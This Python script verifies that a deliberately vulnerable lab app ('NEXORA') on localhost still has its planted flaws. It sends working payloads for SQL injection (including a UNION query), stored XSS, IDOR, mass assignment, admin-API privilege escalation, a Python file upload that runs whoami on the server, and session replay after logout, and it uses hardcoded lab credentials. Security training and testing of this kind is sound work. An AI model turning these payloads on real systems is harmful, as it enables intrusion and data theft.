#!/usr/bin/env python3
"""
Automated end-to-end verification of the NEXORA Enterprise Security Testing Lab.
Verifies MVP functionality and reproducibility of SR-01 through SR-07.
"""
import json
import sys
import urllib.error
import urllib.parse
import urllib.request
import http.cookiejar

BASE_URL = "http://127.0.0.1:8080"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def make_opener(use_cookies=True):
    handlers = [NoRedirect()]
    cj = http.cookiejar.CookieJar()
    if use_cookies:
        handlers.append(urllib.request.HTTPCookieProcessor(cj))
    return urllib.request.build_opener(*handlers), cj


def request(opener, method, path, data=None, headers=None):
    url = BASE_URL + path
    body = None
    req_headers = headers.copy() if headers else {}
    if data is not None:
        if isinstance(data, dict):
            body = json.dumps(data).encode("utf-8")
            req_headers.setdefault("Content-Type", "application/json")
        else:
            body = data.encode("utf-8")
    req = urllib.request.Request(url, data=body, headers=req_headers, method=method)
    try:
        with opener.open(req, timeout=10) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as err:
        return err.code, dict(err.headers), err.read().decode("utf-8", errors="replace")


def main():
    print("=== NEXORA Lab Smoke & Vulnerability Verification ===")

    opener, cj = make_opener()

    # 1. Health & Public endpoints
    code, _, body = request(opener, "GET", "/api/health")
    assert code == 200 and '"connected"' in body, f"Health check failed: {code} {body}"
    print("[PASS] /api/health -> 200 connected")

    code, _, body = request(opener, "GET", "/api/company")
    assert code == 200 and json.loads(body)["employee_count"] == 16, f"Company check failed: {code} {body}"
    print("[PASS] /api/company -> 200 (16 employees)")

    code, _, body = request(opener, "GET", "/")
    assert code == 200 and "NEXORA Technologies" in body, f"Homepage failed: {code}"
    print("[PASS] GET / -> 200 homepage")

    # 2. SR-06: Repeated failed authentication attempts (no lockout / rate limit)
    for i in range(7):
        code, _, _ = request(opener, "POST", "/api/login", {"username": "amine.benali", "password": f"WrongPass{i}"})
        assert code == 401, f"Expected 401 on failed login attempt {i+1}, got {code}"
    print("[PASS] SR-06: 7 consecutive failed logins all returned 401 (no lockout/rate limit)")

    # 3. Valid login as standard employee amine.benali (1001)
    code, _, body = request(opener, "POST", "/api/login", {"username": "amine.benali", "password": "NexoraEmp1!2026"})
    assert code == 200, f"Valid login failed: {code} {body}"
    session_cookie = next((c.value for c in cj if c.name == "nexora_session"), None)
    assert session_cookie, "Missing nexora_session cookie"
    print("[PASS] POST /api/login -> 200 authenticated as amine.benali (employee)")

    # 4. MVP pages
    for path in ["/dashboard", "/directory", "/profile", "/employees/1002"]:
        code, _, _ = request(opener, "GET", path)
        assert code == 200, f"Expected 200 on {path}, got {code}"
    code, _, _ = request(opener, "GET", "/manager")
    assert code == 403, f"Expected 403 on /manager for employee, got {code}"
    print("[PASS] MVP pages & /manager role check verified")

    # 5. SR-01: Horizontal Access Control / IDOR on /api/employees/1002
    code, _, body = request(opener, "GET", "/api/employees/1002")
    data = json.loads(body)
    assert code == 200 and "salary" in data["employee"] and "hr_notes" in data["employee"], f"SR-01 failed: {body}"
    print(f"[PASS] SR-01 (IDOR): /api/employees/1002 leaked salary={data['employee']['salary']} & hr_notes")

    # 6. SR-02: Vertical Privilege Escalation (/admin HTML is 403, /api/admin & /api/admin/users are 200)
    code, _, _ = request(opener, "GET", "/admin")
    assert code == 403, f"Expected 403 on HTML /admin for employee, got {code}"
    code, _, body = request(opener, "GET", "/api/admin")
    assert code == 200 and "total_monthly_payroll" in body, f"SR-02 /api/admin failed: {code} {body}"
    code, _, body = request(opener, "GET", "/api/admin/users")
    assert code == 200 and "youssef.gharbi" in body, f"SR-02 /api/admin/users failed: {code} {body}"
    print("[PASS] SR-02 (Vertical PrivEsc): /admin -> 403, but /api/admin & /api/admin/users -> 200")

    # 7. SR-03: Mass Assignment on PATCH /api/profile + SR-05: Stored XSS in bio
    xss_payload = "<script>alert('NEXORA-XSS')</script>"
    code, _, body = request(
        opener,
        "PATCH",
        "/api/profile",
        {"salary": 9500, "position": "Principal Architect", "bio": xss_payload},
    )
    assert code == 200, f"PATCH /api/profile failed: {code} {body}"
    prof = json.loads(body)["profile"]
    assert prof["salary"] == 9500.0 and prof["position"] == "Principal Architect", f"SR-03 failed: {prof}"
    print("[PASS] SR-03 (Mass Assignment): PATCH /api/profile updated salary=9500 & position")

    code, _, html = request(opener, "GET", "/employees/1001")
    assert code == 200 and xss_payload in html, "SR-05 Stored XSS payload not rendered unescaped"
    print("[PASS] SR-05 (Stored XSS): Unescaped script rendered on /employees/1001")

    # Restore amine.benali's clean profile fields
    request(
        opener,
        "PATCH",
        "/api/profile",
        {
            "salary": 3600,
            "position": "Software Engineer",
            "bio": "Full-stack developer working on internal enterprise tooling.",
        },
    )

    # 8. SR-04: SQL Injection on /api/employees?q=
    sqli_q = urllib.parse.quote("' OR '1'='1")
    code, _, body = request(opener, "GET", f"/api/employees?q={sqli_q}")
    assert code == 200 and len(json.loads(body)["employees"]) == 16, f"SR-04 boolean SQLi failed: {code}"
    err_q = urllib.parse.quote("'")
    code, _, body = request(opener, "GET", f"/api/employees?q={err_q}")
    assert code == 500 and "Database query error" in body, f"SR-04 error SQLi failed: {code} {body}"
    print("[PASS] SR-04 (SQL Injection): /api/employees?q= vulnerable to boolean & error-based SQLi")

    # 9. SR-08: Cleartext HTTP without TLS redirect
    assert BASE_URL.startswith("http://"), "Expected plain HTTP target for SR-08"
    print("[PASS] SR-08 (Cleartext HTTP): Application communicates over unencrypted HTTP (port 8080)")

    # 10. SC-01: Chained Attack (SQLi -> targeted login on designated weak account rami.tounsi)
    union_q = urllib.parse.quote("' UNION SELECT employee_id, username, role, corporate_email, department, position, 'bio' FROM users JOIN employees USING (employee_id) WHERE username='rami.tounsi'--")
    code, _, body = request(opener, "GET", f"/api/employees?q={union_q}")
    assert code == 200 and "rami.tounsi" in body, f"SC-01 SQLi user enum failed: {code} {body}"
    sc_opener, _ = make_opener()
    code, _, body = request(sc_opener, "POST", "/api/login", {"username": "rami.tounsi", "password": "rami2026"})
    assert code == 200, f"SC-01 targeted weak login failed: {code} {body}"
    print("[PASS] SC-01 (Chained SQLi + Targeted Password Guessing): Discovered rami.tounsi and authenticated with rami2026")

    # 11. SR-09: Unrestricted File Upload Leading to Server-Side Code Execution (whoami)
    boundary = "----NexoraBoundary7391"
    py_script = "import subprocess; print(subprocess.check_output(['whoami']).decode().strip())"
    multipart_body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="file"; filename="diag_check.py"\r\n'
        f"Content-Type: text/x-python\r\n\r\n"
        f"{py_script}\r\n"
        f"--{boundary}--\r\n"
    )
    code, _, body = request(
        opener,
        "POST",
        "/api/documents",
        data=multipart_body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
    )
    assert code == 201, f"SR-09 upload failed: {code} {body}"
    code, _, body = request(opener, "GET", "/api/documents/diag_check.py")
    doc_res = json.loads(body)
    assert code == 200 and doc_res["output"].strip() == "nexora", f"SR-09 execution failed: {code} {body}"
    print("[PASS] SR-09 (Unrestricted File Upload -> RCE): Executed diag_check.py as non-root user 'nexora'")

    # 12. SR-07: Session Invalidation After Logout
    code, _, _ = request(opener, "POST", "/api/logout")
    assert code == 200, f"Logout failed: {code}"
    raw_opener, _ = make_opener(use_cookies=False)
    code, _, body = request(raw_opener, "GET", "/api/profile", headers={"Cookie": f"nexora_session={session_cookie}"})
    assert code == 200 and "amine.benali" in body, f"SR-07 failed: expected 200 on replayed session, got {code}"
    print("[PASS] SR-07 (Session Invalidation): Replayed cookie after /api/logout still returned 200")

    print("\nALL CHECKS PASSED!")


if __name__ == "__main__":
    try:
        main()
    except AssertionError as exc:
        print(f"[FAIL] {exc}", file=sys.stderr)
        sys.exit(1)
